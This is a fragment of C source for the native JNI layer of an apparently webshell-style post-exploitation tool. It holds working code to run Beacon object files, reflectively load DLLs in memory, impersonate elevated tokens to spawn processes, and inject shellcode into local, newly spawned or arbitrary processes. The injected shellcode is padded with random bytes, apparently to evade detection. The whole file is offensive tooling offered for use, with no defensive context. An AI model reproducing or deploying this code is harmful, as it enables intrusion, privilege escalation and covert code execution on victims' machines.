    } else if (si.wProcessorArchitecture == PROCESSOR_ARCHITECTURE_INTEL) {
        strcpy(buf, "x86");
    } else {
        strcpy(buf, "unknown");
    }
    return make_result_array(env, 1, buf, strlen(buf), NULL);
}

JNIEXPORT jobjectArray JNICALL Java_zq7kx_modules_BofModule_inspectCoffNative(JNIEnv *env, jclass cls,
                                                                              jbyteArray coff) {
    jsize len = (*env)->GetArrayLength(env, coff);
    unsigned char *buf;
    char info[8192];
    int ok = 0, is_x64 = 0;
    jobjectArray ret;
    (void)cls;
    buf = (unsigned char *)malloc((size_t)(len > 0 ? len : 1));
    if (!buf) return make_result_array(env, 0, NULL, 0, "out of memory");
    (*env)->GetByteArrayRegion(env, coff, 0, len, (jbyte *)buf);
    coff_inspect(buf, (size_t)len, info, sizeof(info), &is_x64, &ok);
    free(buf);
    ret = make_result_array(env, ok, info, strlen(info), ok ? NULL : info);
    return ret;
}

JNIEXPORT jobjectArray JNICALL Java_zq7kx_modules_BofModule_runCoffNative(JNIEnv *env, jclass cls,
                                                                          jbyteArray coff,
                                                                          jstring func,
                                                                          jbyteArray args) {
    jsize len = (*env)->GetArrayLength(env, coff);
    unsigned char *buf;
    unsigned char *abuf = NULL;
    jsize alen = 0;
    const char *fname = NULL;
    native_result res;
    jobjectArray ret;
    (void)cls;
    memset(&res, 0, sizeof(res));
    buf = (unsigned char *)malloc((size_t)(len > 0 ? len : 1));
    if (!buf) return make_result_array(env, 0, NULL, 0, "out of memory");
    (*env)->GetByteArrayRegion(env, coff, 0, len, (jbyte *)buf);
    if (func) fname = (*env)->GetStringUTFChars(env, func, NULL);
    if (args) {
        alen = (*env)->GetArrayLength(env, args);
        if (alen > 0) {
            abuf = (unsigned char *)malloc((size_t)alen);
            if (abuf) (*env)->GetByteArrayRegion(env, args, 0, alen, (jbyte *)abuf);
        }
    }
    lock_init();
    out_reset();
    coff_run(buf, (size_t)len, fname, abuf, (int)alen, &res);
    lock_leave();
    if (func && fname) (*env)->ReleaseStringUTFChars(env, func, fname);
    free(abuf);
    free(buf);
    ret = make_result_array(env, res.ok, res.out, res.out_len, res.err);
    free(res.out);
    return ret;
}


/* ------------------------------------------------------------------------- */
/* JNI entry points: BofModule process helpers (native, no PowerShell)       */
/* ------------------------------------------------------------------------- */
static void proc_owner_utf8(DWORD pid, char *out, size_t cap) {
    HANDLE p;
    HANDLE token = NULL;
    out[0] = 0;
    p = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    if (!p) p = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
    if (!p) {
        if (pid == 0 || pid == 4) snprintf(out, cap, "SYSTEM");
        return;
    }
    if (OpenProcessToken(p, TOKEN_QUERY, &token)) {
        DWORD len = 0;
        GetTokenInformation(token, TokenUser, NULL, 0, &len);
        if (len > 0) {
            unsigned char *buf = (unsigned char *)malloc(len);
            if (buf) {
                if (GetTokenInformation(token, TokenUser, buf, len, &len)) {
                    TOKEN_USER *tu = (TOKEN_USER *)buf;
                    WCHAR name[256];
                    WCHAR dom[256];
                    DWORD nl = 256, dl = 256;
                    SID_NAME_USE use;
                    if (LookupAccountSidW(NULL, tu->User.Sid, name, &nl, dom, &dl, &use)) {
                        char u8[512], d8[512];
                        int un = WideCharToMultiByte(CP_UTF8, 0, name, (int)nl, u8, sizeof(u8) - 1, NULL, NULL);
                        int dn = WideCharToMultiByte(CP_UTF8, 0, dom, (int)dl, d8, sizeof(d8) - 1, NULL, NULL);
                        u8[un > 0 ? un : 0] = 0;
                        d8[dn > 0 ? dn : 0] = 0;
                        if (d8[0] && u8[0]) snprintf(out, cap, "%s\\%s", d8, u8);
                        else if (u8[0]) snprintf(out, cap, "%s", u8);
                        else if (d8[0]) snprintf(out, cap, "%s", d8);
                    }
                }
                free(buf);
            }
        }
        CloseHandle(token);
    }
    CloseHandle(p);
    if (!out[0] && (pid == 0 || pid == 4)) snprintf(out, cap, "SYSTEM");
}

JNIEXPORT jobjectArray JNICALL Java_zq7kx_modules_TaskManagerModule_listProcessesNative(JNIEnv *env, jclass cls) {
    typedef struct {
        DWORD pid;
        DWORD ppid;
        char name[260];
        char user[512];
    } proc_row;
    proc_row *rows = NULL;
    size_t count = 0, cap = 0;
    HANDLE snap;
    PROCESSENTRY32W pe;
    jclass obj_cls;
    jobjectArray outer;
    size_t i;
    (void)cls;

    obj_cls = (*env)->FindClass(env, "java/lang/Object");
    if (!obj_cls) return NULL;
    snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) {
        return (*env)->NewObjectArray(env, 0, obj_cls, NULL);
    }
    memset(&pe, 0, sizeof(pe));
    pe.dwSize = sizeof(pe);
    if (Process32FirstW(snap, &pe)) {
        do {
            if (count == cap) {
                size_t ncap = cap ? cap * 2 : 256;
                proc_row *nr = (proc_row *)realloc(rows, ncap * sizeof(proc_row));
                if (!nr) break;
                rows = nr;
                cap = ncap;
            }
            memset(&rows[count], 0, sizeof(proc_row));
            rows[count].pid = pe.th32ProcessID;
            rows[count].ppid = pe.th32ParentProcessID;
            WideCharToMultiByte(CP_UTF8, 0, pe.szExeFile, -1, rows[count].name, sizeof(rows[count].name) - 1, NULL, NULL);
            proc_owner_utf8(pe.th32ProcessID, rows[count].user, sizeof(rows[count].user));
            count++;
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);

    outer = (*env)->NewObjectArray(env, (jsize)count, obj_cls, NULL);
    for (i = 0; i < count; i++) {
        jobjectArray row = (*env)->NewObjectArray(env, 4, obj_cls, NULL);
        char pidbuf[32], ppidbuf[32];
        jstring jv;
        snprintf(pidbuf, sizeof(pidbuf), "%lu", (unsigned long)rows[i].pid);
        snprintf(ppidbuf, sizeof(ppidbuf), "%lu", (unsigned long)rows[i].ppid);
        jv = (*env)->NewStringUTF(env, pidbuf);
        (*env)->SetObjectArrayElement(env, row, 0, jv);
        (*env)->DeleteLocalRef(env, jv);
        jv = (*env)->NewStringUTF(env, ppidbuf);
        (*env)->SetObjectArrayElement(env, row, 1, jv);
        (*env)->DeleteLocalRef(env, jv);
        jv = (*env)->NewStringUTF(env, rows[i].name);
        (*env)->SetObjectArrayElement(env, row, 2, jv);
        (*env)->DeleteLocalRef(env, jv);
        jv = (*env)->NewStringUTF(env, rows[i].user);
        (*env)->SetObjectArrayElement(env, row, 3, jv);
        (*env)->DeleteLocalRef(env, jv);
        (*env)->SetObjectArrayElement(env, outer, (jsize)i, row);
        (*env)->DeleteLocalRef(env, row);
    }
    free(rows);
    return outer;
}

JNIEXPORT jboolean JNICALL Java_zq7kx_modules_TaskManagerModule_killProcessNative(JNIEnv *env, jclass cls, jint pid) {
    HANDLE p;
    BOOL ok;
    (void)cls;
    (void)env;
    if (pid <= 0) return JNI_FALSE;
    p = OpenProcess(PROCESS_TERMINATE, FALSE, (DWORD)pid);
    if (!p) return JNI_FALSE;
    ok = TerminateProcess(p, 1);
    CloseHandle(p);
    return ok ? JNI_TRUE : JNI_FALSE;
}

/* ------------------------------------------------------------------------- */
/* JNI entry points: ReflectiveDllModule                                     */
/* ------------------------------------------------------------------------- */
JNIEXPORT jobjectArray JNICALL Java_zq7kx_modules_ReflectiveDllModule_runReflectiveDllNative(
    JNIEnv *env, jclass cls, jbyteArray dll, jstring export_name, jstring args) {
    jsize len = (*env)->GetArrayLength(env, dll);
    unsigned char *buf;
    const char *exp = NULL;
    char err[512];
    uint64_t base = 0;
    int ok = 0;
    const char *out_text = NULL;
    char retbuf[4096];
    (void)cls;
    memset(err, 0, sizeof(err));
    retbuf[0] = 0;
    buf = (unsigned char *)malloc((size_t)(len > 0 ? len : 1));
    if (!buf) return make_result_array(env, 0, NULL, 0, "out of memory");
    (*env)->GetByteArrayRegion(env, dll, 0, len, (jbyte *)buf);
    if (export_name) exp = (*env)->GetStringUTFChars(env, export_name, NULL);
    lock_init();
    out_reset();
    if (load_pe64(buf, (size_t)len, &base, err, sizeof(err), NULL)) {
        const IMAGE_DOS_HEADER *dos = (const IMAGE_DOS_HEADER *)(uintptr_t)base;
        const IMAGE_NT_HEADERS64 *nt = (const IMAGE_NT_HEADERS64 *)(uintptr_t)(base + dos->e_lfanew);
        uint64_t entry = base + nt->OptionalHeader.AddressOfEntryPoint;
        if (nt->OptionalHeader.AddressOfEntryPoint) {
            typedef BOOL(WINAPI * dllmain_fn)(HINSTANCE, DWORD, LPVOID);
            dllmain_fn dm = (dllmain_fn)(uintptr_t)entry;
            if (!dm((HINSTANCE)(uintptr_t)base, DLL_PROCESS_ATTACH, NULL)) {
                set_err(err, sizeof(err), "DllMain returned FALSE");
                ok = 0;
            } else {
                ok = 1;
            }
        } else {
            ok = 1;
        }
        if (ok && exp && exp[0]) {
            void *fx = pe64_find_export(base, exp);
            if (!fx) {
                snprintf(err, sizeof(err), "export not found: %s", exp);
                ok = 0;
            } else {
                const char *argstr = NULL;
                if (args) argstr = (*env)->GetStringUTFChars(env, args, NULL);
                {
                    typedef const char *(*string_string_cdecl)(const char *, const char *);
                    string_string_cdecl fn = (string_string_cdecl)fx;
                    const char *rv = fn(argstr ? argstr : "", NULL);
                    if (rv) {
                        strncpy(retbuf, rv, sizeof(retbuf) - 1);
                        retbuf[sizeof(retbuf) - 1] = 0;
                        out_text = retbuf;
                    }
                }
                if (argstr) (*env)->ReleaseStringUTFChars(env, args, argstr);
            }
        }
    }
    lock_leave();
    if (export_name && exp) (*env)->ReleaseStringUTFChars(env, export_name, exp);
    free(buf);
    if (g_out_len > 0) {
        /* append captured Beacon output if any */
        size_t n = g_out_len < sizeof(retbuf) - 1 ? g_out_len : sizeof(retbuf) - 1;
        memcpy(retbuf, g_out, n);
        retbuf[n] = 0;
        out_text = retbuf;
    }
    {
        jobjectArray ret = make_result_array(env, ok, out_text, out_text ? strlen(out_text) : 0, err);
        return ret;
    }
}

/* ------------------------------------------------------------------------- */
/* JNI entry points: ShellcodeModule                                         */
/*                                                                           */
/* Reference: Godzilla's GodzillaJna AsmCodeLoad (JNA VirtualAllocEx +       */
/* WriteProcessMemory + CreateRemoteThread with pipe stdout capture).  Here  */
/* the same operations are provided by our own native helper, so the Java    */
/* runtime does not need to ship / extract GodzillaJna.jar or jnidispatch.   */
/* ------------------------------------------------------------------------- */
#define SC_PAD_LEN 533504u
#define SC_PIPE_MAX (4u * 1024u * 1024u)

static WCHAR *sc_utf8_to_wide(const char *s) {
    int n;
    WCHAR *w;
    if (!s) return NULL;
    n = MultiByteToWideChar(CP_UTF8, 0, s, -1, NULL, 0);
    if (n <= 0) return NULL;
    w = (WCHAR *)malloc((size_t)n * sizeof(WCHAR));
    if (!w) return NULL;
    if (MultiByteToWideChar(CP_UTF8, 0, s, -1, w, n) <= 0) {
        free(w);
        return NULL;
    }
    return w;
}

static size_t sc_read_pipe(HANDLE hRead, int wait_ms, unsigned char *out, size_t cap) {
    size_t total = 0;
    ULONGLONG start = GetTickCount64();
    for (;;) {
        DWORD avail = 0;
        DWORD want, got = 0;
        if (!PeekNamedPipe(hRead, NULL, 0, NULL, &avail, NULL)) break;
        if (avail > 0) {
            if (total >= cap) break;
            want = (DWORD)((cap - total) > 4096 ? 4096 : (cap - total));
            if (!ReadFile(hRead, out + total, want, &got, NULL)) break;
            if (got == 0) break;
            total += got;
            continue;
        }
        if (wait_ms <= 0) break;
        if (GetTickCount64() - start >= (ULONGLONG)wait_ms) break;
        Sleep(50);
    }
    return total;
}


/* ------------------------------------------------------------------------- */
/* TokenManager shared state (glutton-style elevated context)                 */
/* ------------------------------------------------------------------------- */
static HANDLE g_elev_token = NULL;
static char g_elev_ctx_id[160] = "";
static CRITICAL_SECTION g_tok_cs;
static LONG g_tok_cs_init = 0;

static void tm_lock(void) {
    if (InterlockedCompareExchange(&g_tok_cs_init, 1, 0) == 0) {
        InitializeCriticalSection(&g_tok_cs);
    }
    EnterCriticalSection(&g_tok_cs);
}
static void tm_unlock(void) { LeaveCriticalSection(&g_tok_cs); }

static void tm_enable_priv(HANDLE tok, const WCHAR *name) {
    TOKEN_PRIVILEGES tp;
    LUID luid;
    if (!tok || !LookupPrivilegeValueW(NULL, name, &luid)) return;
    tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid = luid;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    AdjustTokenPrivileges(tok, FALSE, &tp, sizeof(tp), NULL, NULL);
}

/* Create a process under the active elevated token when one is registered. */
static BOOL tm_create_process(LPCWSTR cmdline, BOOL inherit, DWORD flags,
                              STARTUPINFOW *si, PROCESS_INFORMATION *pi,
                              char *err, size_t errcap) {
    HANDLE tok = NULL;
    HANDLE primary = NULL;
    HANDLE proc_tok = NULL;
    HANDLE thr_tok = NULL;
    BOOL had_thread_token = FALSE;
    BOOL did_impersonate = FALSE;
    BOOL ok;
    DWORD e = 0;
    tm_lock();
    tok = g_elev_token;
    tm_unlock();
    if (!tok) {
        return CreateProcessW(NULL, (LPWSTR)cmdline, NULL, NULL, inherit, flags, NULL, NULL, si, pi);
    }
    if (!DuplicateTokenEx(tok, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &primary)) {
        snprintf(err, errcap, "DuplicateTokenEx failed: %lu", (unsigned long)GetLastError());
        return FALSE;
    }
    /*
     * CreateProcessAsUserW checks SeAssignPrimaryTokenPrivilege / SeIncreaseQuotaPrivilege
     * against the caller's *effective* token (thread token when impersonating). Make sure the
     * thread is impersonating the elevated token and that its privileges are enabled, instead
     * of relying only on the original service/AppPool process token which may not hold them.
     */
    if (OpenThreadToken(GetCurrentThread(), TOKEN_QUERY, TRUE, &thr_tok)) {
        had_thread_token = TRUE;
        CloseHandle(thr_tok);
        thr_tok = NULL;
    }
    if (!had_thread_token && ImpersonateLoggedOnUser(tok)) {
        did_impersonate = TRUE;
    }
    if (OpenThreadToken(GetCurrentThread(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, TRUE, &thr_tok)) {
        tm_enable_priv(thr_tok, L"SeAssignPrimaryTokenPrivilege");
        tm_enable_priv(thr_tok, L"SeIncreaseQuotaPrivilege");
        CloseHandle(thr_tok);
    }
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &proc_tok)) {
        tm_enable_priv(proc_tok, L"SeAssignPrimaryTokenPrivilege");
        tm_enable_priv(proc_tok, L"SeIncreaseQuotaPrivilege");
        CloseHandle(proc_tok);
    }
    ok = CreateProcessAsUserW(primary, NULL, (LPWSTR)cmdline, NULL, NULL, inherit, flags,
                              NULL, NULL, si, pi);
    if (!ok) {
        e = GetLastError();
        /* AppPool/service identities normally hold SeImpersonatePrivilege but not
         * SeAssignPrimaryTokenPrivilege. Fall back to CreateProcessWithTokenW with the same
         * STARTUPINFO (its std handles are duplicated by seclogon, matching glutton). */
        if (CreateProcessWithTokenW(tok, 0, NULL, (LPWSTR)cmdline, flags, NULL, NULL, si, pi)) {
            ok = TRUE;
            e = 0;
        } else if (CreateProcessWithTokenW(tok, 1, NULL, (LPWSTR)cmdline, flags, NULL, NULL, si, pi)) {
            ok = TRUE;
            e = 0;
        }
        if (!ok) e = GetLastError();
    }
    if (did_impersonate) RevertToSelf();
    CloseHandle(primary);
    if (!ok) {
        snprintf(err, errcap, "CreateProcessAsUserW/WithTokenW failed: %lu", (unsigned long)e);
    }
    return ok;
}

static int sc_spawn_inject(const WCHAR *cmdline, const unsigned char *sc, size_t sc_len,
                           int wait_ms, int terminate,
                           unsigned char **out_buf, size_t *out_len,
                           char *err, size_t errcap) {
    HANDLE hRead = NULL, hWrite = NULL;
    HANDLE hThread = NULL;
    SECURITY_ATTRIBUTES sa;
    STARTUPINFOW si;
    PROCESS_INFORMATION pi;
    WCHAR *cmd = NULL;
    unsigned char *padded = NULL;
    unsigned char *out = NULL;
    size_t total = SC_PAD_LEN + sc_len;
    size_t got = 0;
    SIZE_T written = 0;
    LPVOID remote = NULL;
    DWORD e = 0;
    size_t i;
    unsigned int seed;
    int ok = 0;

    memset(err, 0, errcap);
    if (!sc || sc_len == 0) {
        snprintf(err, errcap, "shellcode is empty");
        return 0;
    }
    memset(&sa, 0, sizeof(sa));
    memset(&si, 0, sizeof(si));
    memset(&pi, 0, sizeof(pi));
    sa.nLength = sizeof(sa);
    sa.bInheritHandle = TRUE;

    if (!CreatePipe(&hRead, &hWrite, &sa, 0)) {
        e = GetLastError();
        snprintf(err, errcap, "Cannot create pipe errcode:%lu", (unsigned long)e);
        return 0;
    }
    SetHandleInformation(hRead, HANDLE_FLAG_INHERIT, 0);
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES;
    si.hStdOutput = hWrite;
    si.hStdError = hWrite;

    if (cmdline && cmdline[0]) {
        size_t n = wcslen(cmdline) + 1;
        cmd = (WCHAR *)malloc(n * sizeof(WCHAR));
        if (!cmd) {
            snprintf(err, errcap, "out of memory");
            goto done;
        }
        memcpy(cmd, cmdline, n * sizeof(WCHAR));
    } else {
        WCHAR sysdir[260];
        UINT n = GetSystemDirectoryW(sysdir, 260);
        if (n == 0 || n >= 250) {
            snprintf(err, errcap, "cannot resolve system directory");
            goto done;
        }
        cmd = (WCHAR *)malloc((n + 32) * sizeof(WCHAR));
        if (!cmd) {
            snprintf(err, errcap, "out of memory");
            goto done;
        }
        swprintf(cmd, n + 32, L"%ls\\rundll32.exe", sysdir);
    }

    if (!tm_create_process(cmd, TRUE, CREATE_SUSPENDED | CREATE_NO_WINDOW, &si, &pi,
                           err, errcap)) {
        if (err[0] == 0) {
            e = GetLastError();
            snprintf(err, errcap, "Cannot create process errcode:%lu", (unsigned long)e);
        }
        goto done;
    }
    CloseHandle(hWrite);
    hWrite = NULL;

    padded = (unsigned char *)malloc(total);
    if (!padded) {
        snprintf(err, errcap, "out of memory");
        goto done;
    }
    seed = (unsigned int)GetTickCount() ^ (unsigned int)(uintptr_t)padded;
    for (i = 0; i < SC_PAD_LEN; i++) {
        seed = seed * 1103515245u + 12345u;
        padded[i] = (unsigned char)(seed >> 16);
    }
    memcpy(padded + SC_PAD_LEN, sc, sc_len);

    remote = VirtualAllocEx(pi.hProcess, NULL, total, MEM_COMMIT | MEM_RESERVE,
                            PAGE_EXECUTE_READWRITE);
    if (!remote) {
        e = GetLastError();
        snprintf(err, errcap, "Cannot alloc memory errcode:%lu", (unsigned long)e);
        goto done;
    }
    if (!WriteProcessMemory(pi.hProcess, remote, padded, total, &written) || written != total) {
        e = GetLastError();
        snprintf(err, errcap, "Cannot WriteProcessMemory errcode:%lu", (unsigned long)e);
        goto done;
    }
    hThread = CreateRemoteThread(pi.hProcess, NULL, 0,
                                 (LPTHREAD_START_ROUTINE)((unsigned char *)remote + SC_PAD_LEN),
                                 NULL, 0, NULL);
    if (!hThread) {
        e = GetLastError();
        snprintf(err, errcap, "Cannot CreateRemoteThread errcode:%lu", (unsigned long)e);
        goto done;
    }

    out = (unsigned char *)malloc(SC_PIPE_MAX);
    if (!out) {
        snprintf(err, errcap, "out of memory");
        goto done;
    }
    out[0] = 'o';
    out[1] = 'k';
    out[2] = '\n';
    got = sc_read_pipe(hRead, wait_ms, out + 3, SC_PIPE_MAX - 3);
    *out_buf = out;
    *out_len = 3 + got;
    out = NULL;
    ok = 1;

done:
    if (terminate && pi.hProcess) {
        TerminateProcess(pi.hProcess, 0);
        WaitForSingleObject(pi.hProcess, 200);
    }
    if (hThread) CloseHandle(hThread);
    if (pi.hThread) CloseHandle(pi.hThread);
    if (pi.hProcess) CloseHandle(pi.hProcess);
    if (hWrite) CloseHandle(hWrite);
    if (hRead) CloseHandle(hRead);
    if (out) free(out);
    if (padded) free(padded);
    if (cmd) free(cmd);
    return ok;
}

static int sc_local_run(const unsigned char *sc, size_t sc_len, int wait_ms,
                        unsigned char **out_buf, size_t *out_len,
                        char *err, size_t errcap) {
    LPVOID mem;
    HANDLE hThread;
    DWORD tid = 0;
    char msg[128];
    int n;
    memset(err, 0, errcap);
    if (!sc || sc_len == 0) {
        snprintf(err, errcap, "shellcode is empty");
        return 0;
    }
    mem = VirtualAlloc(NULL, sc_len, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!mem) {
        snprintf(err, errcap, "VirtualAlloc failed errcode:%lu",
                 (unsigned long)GetLastError());
        return 0;
    }
    memcpy(mem, sc, sc_len);
    FlushInstructionCache(GetCurrentProcess(), mem, sc_len);
    hThread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)mem, NULL, 0, &tid);
    if (!hThread) {
        snprintf(err, errcap, "CreateThread failed errcode:%lu",
                 (unsigned long)GetLastError());
        VirtualFree(mem, 0, MEM_RELEASE);
        return 0;
    }
    if (wait_ms > 0) WaitForSingleObject(hThread, (DWORD)wait_ms);
    CloseHandle(hThread);
    n = snprintf(msg, sizeof(msg), "ok tid=%lu\n", (unsigned long)tid);
    if (n < 0) n = 0;
    *out_buf = (unsigned char *)malloc((size_t)n + 1);
    if (!*out_buf) {
        snprintf(err, errcap, "out of memory");
        return 0;
    }
    memcpy(*out_buf, msg, (size_t)n + 1);
    *out_len = (size_t)n;
    return 1;
}

static int sc_inject_pid(int pid, const unsigned char *sc, size_t sc_len, int wait_ms,
                         unsigned char **out_buf, size_t *out_len,
                         char *err, size_t errcap) {
    HANDLE proc = NULL, hThread = NULL;
    LPVOID remote = NULL;
    SIZE_T written = 0;
    DWORD tid = 0;
    char msg[128];
    int n;
    int ok = 0;
    memset(err, 0, errcap);
    if (pid <= 0) {
        snprintf(err, errcap, "invalid pid");
        return 0;
    }
    if (!sc || sc_len == 0) {
        snprintf(err, errcap, "shellcode is empty");
        return 0;
    }
    proc = OpenProcess(PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION | PROCESS_VM_WRITE |
                           PROCESS_QUERY_INFORMATION,
                       FALSE, (DWORD)pid);
    if (!proc) {
        snprintf(err, errcap, "OpenProcess failed errcode:%lu",
                 (unsigned long)GetLastError());
        return 0;
    }
    remote = VirtualAllocEx(proc, NULL, sc_len, MEM_COMMIT | MEM_RESERVE,
                            PAGE_EXECUTE_READWRITE);
    if (!remote) {
        snprintf(err, errcap, "VirtualAllocEx failed errcode:%lu",
                 (unsigned long)GetLastError());
        goto done;
    }
    if (!WriteProcessMemory(proc, remote, sc, sc_len, &written) || written != sc_len) {
        snprintf(err, errcap, "WriteProcessMemory failed errcode:%lu",
                 (unsigned long)GetLastError());
        goto done;
    }
    hThread = CreateRemoteThread(proc, NULL, 0, (LPTHREAD_START_ROUTINE)remote, NULL, 0, &tid);
    if (!hThread) {
        snprintf(err, errcap, "CreateRemoteThread failed errcode:%lu",
                 (unsigned long)GetLastError());
        goto done;
    }
    if (wait_ms > 0) WaitForSingleObject(hThread, (DWORD)wait_ms);
    n = snprintf(msg, sizeof(msg), "ok pid=%d tid=%lu\n", pid, (unsigned long)tid);
    if (n < 0) n = 0;
    *out_buf = (unsigned char *)malloc((size_t)n + 1);
    if (!*out_buf) {
        snprintf(err, errcap, "out of memory");
        goto done;
    }
    memcpy(*out_buf, msg, (size_t)n + 1);
    *out_len = (size_t)n;
    ok = 1;

done:
    if (hThread) CloseHandle(hThread);
    if (proc) CloseHandle(proc);
    return ok;
}

static unsigned char *sc_extract_bytes(JNIEnv *env, jbyteArray arr, jsize *out_len) {
    jsize len;
    unsigned char *buf;
    if (!arr) return NULL;
    len = (*env)->GetArrayLength(env, arr);
    if (len <= 0 || len > (16 * 1024 * 1024)) return NULL;
    buf = (unsigned char *)malloc((size_t)len);
    if (!buf) return NULL;
    (*env)->GetByteArrayRegion(env, arr, 0, len, (jbyte *)buf);
    *out_len = len;
    return buf;
}

JNIEXPORT jobjectArray JNICALL Java_zq7kx_modules_ShellcodeModule_loadLocalNative(
    JNIEnv *env, jclass cls, jbyteArray shellcode, jint wait_ms) {
    jsize len = 0;
    unsigned char *buf = sc_extract_bytes(env, shellcode, &len);
    unsigned char *out = NULL;
    size_t out_len = 0;
    char err[512];
    int ok;
    jobjectArray ret;
    (void)cls;
    if (!buf) return make_result_array(env, 0, NULL, 0, "shellcode is empty or too large");
    ok = sc_local_run(buf, (size_t)len, (int)wait_ms, &out, &out_len, err, sizeof(err));
    free(buf);
    ret = make_result_array(env, ok, out, out_len, err);
    if (out) free(out);
    return ret;
}

JNIEXPORT jobjectArray JNICALL Java_zq7kx_modules_ShellcodeModule_spawnInjectNative(
    JNIEnv *env, jclass cls, jstring exe, jbyteArray shellcode, jint wait_ms,
    jboolean terminate) {
    jsize len = 0;
    unsigned char *buf = sc_extract_bytes(env, shellcode, &len);
    const char *exe_utf8 = NULL;
    WCHAR *exe_w = NULL;
    unsigned char *out = NULL;
    size_t out_len = 0;
    char err[512];
    int ok = 0;
    jobjectArray ret;
    (void)cls;
    if (!buf) return make_result_array(env, 0, NULL, 0, "shellcode is empty or too large");
    if (exe) {
        exe_utf8 = (*env)->GetStringUTFChars(env, exe, NULL);
        if (exe_utf8 && exe_utf8[0]) exe_w = sc_utf8_to_wide(exe_utf8);
    }
    if (exe_utf8 && exe_utf8[0] && !exe_w) {
        snprintf(err, sizeof(err), "invalid excuteFile path");
    } else {
        ok = sc_spawn_inject(exe_w, buf, (size_t)len, (int)wait_ms,
                             terminate ? 1 : 0, &out, &out_len, err, sizeof(err));
    }
    if (exe_utf8) (*env)->ReleaseStringUTFChars(env, exe, exe_utf8);
    if (exe_w) free(exe_w);
    free(buf);
    ret = make_result_array(env, ok, out, out_len, err);
    if (out) free(out);
    return ret;
}

JNIEXPORT jobjectArray JNICALL Java_zq7kx_modules_ShellcodeModule_injectPidNative(
    JNIEnv *env, jclass cls, jint pid, jbyteArray shellcode, jint wait_ms) {
    jsize len = 0;
    unsigned char *buf = sc_extract_bytes(env, shellcode, &len);
    unsigned char *out = NULL;
    size_t out_len = 0;
    char err[512];
    int ok;
    jobjectArray ret;
    (void)cls;
    if (!buf) return make_result_array(env, 0, NULL, 0, "shellcode is empty or too large");
    ok = sc_inject_pid((int)pid, buf, (size_t)len, (int)wait_ms, &out, &out_len,
                       err, sizeof(err));
    free(buf);
    ret = make_result_array(env, ok, out, out_len, err);
    if (out) free(out);
    return ret;
}

/* ------------------------------------------------------------------------- */
/* Helper: UTF-8 <-> UTF-16 (no JNI charset quirks on old JDKs)              */
/* ------------------------------------------------------------------------- */
static unsigned char *sc_wide_to_utf8(const WCHAR *w, int *out_len) {
    int n = WideCharToMultiByte(CP_UTF8, 0, w, -1, NULL, 0, NULL, NULL);
    unsigned char *b;
    if (n <= 0) return NULL;
    b = (unsigned char *)malloc((size_t)n);
    if (!b) return NULL;
    WideCharToMultiByte(CP_UTF8, 0, w, -1, (char *)b, n, NULL, NULL);
    if (out_len) *out_len = n - 1;
    return b;
}

static unsigned char *sc_b64_decode(const char *s, size_t len, size_t *out_len) {
    static const signed char T[256] = {
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,62,-1,-1,-1,63,52,53,54,55,56,57,58,59,60,61,-1,-1,-1,-1,-1,-1,
        -1, 0, 1, 2, 3, 4, 5, 6, 7, 8, 9,10,11,12,13,14,15,16,17,18,19,20,21,22,23,24,25,-1,-1,-1,-1,-1,
        -1,26,27,28,29,30,31,32,33,34,35,36,37,38,39,40,41,42,43,44,45,46,47,48,49,50,51,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1
    };
    unsigned char *out;
    size_t i, o = 0;
    int acc = 0, bits = 0;
    out = (unsigned char *)malloc(len / 4 * 3 + 3);
    if (!out) return NULL;
    for (i = 0; i < len; i++) {
        unsigned char c = (unsigned char)s[i];
        int v;
        if (c == '=') break;
        if (c == ' ' || c == '\r' || c == '\n' || c == '\t') continue;
        if (c >= 128) { free(out); return NULL; }
        v = T[c];
        if (v < 0) {
            free(out);
            return NULL;
        }
        acc = (acc << 6) | v;
        bits += 6;
        if (bits >= 8) {
            bits -= 8;
            out[o++] = (unsigned char)((acc >> bits) & 0xff);
        }
    }
    *out_len = o;
    return out;
}

static int sc_b64_encode(const unsigned char *data, size_t len, unsigned char *out) {
    static const char *ALPHA = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    size_t i, o = 0;
    for (i = 0; i < len; i += 3) {
        unsigned b0 = data[i];
        unsigned b1 = i + 1 < len ? data[i + 1] : 0;
        unsigned b2 = i + 2 < len ? data[i + 2] : 0;
        out[o++] = (unsigned char)ALPHA[b0 >> 2];
        out[o++] = (unsigned char)ALPHA[((b0 & 3) << 4) | (b1 >> 4)];
        out[o++] = (unsigned char)(i + 1 < len ? ALPHA[((b1 & 15) << 2) | (b2 >> 6)] : '=');
        out[o++] = (unsigned char)(i + 2 < len ? ALPHA[b2 & 63] : '=');
    }
    return (int)o;
}

/* ------------------------------------------------------------------------- */
